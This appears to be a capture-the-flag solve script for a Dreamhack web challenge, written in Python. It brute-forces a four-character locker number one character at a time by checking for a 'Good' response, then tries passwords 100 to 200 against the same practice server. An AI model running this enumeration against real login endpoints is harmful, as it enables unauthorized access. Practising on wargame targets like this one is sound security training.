    import requests
    import string
    import re

    URL = 'http://host3.dreamhack.games:10559'

    alphanumeric = string.ascii_lowercase + string.digits

    locker_num = ''

    for i in range(4):
        for j in alphanumeric:
            r = requests.post(URL, data={'locker_num': f'{locker_num + j}'})
            res = re.findall(r'<pre>(.*?)</pre>', r.text)
            if res[0] =='Good':
                locker_num += j
                break

    print('locker_num:', locker_num)

    for i in range(100, 201):
        print(i)
        r = requests.post(URL, data={'locker_num': f'{locker_num}', 'password': f'{i}'})
        res = re.findall(r'<pre>(.*?)</pre>', r.text)
        if res[0] == "Good":
            continue
        else:
            print(res)
            break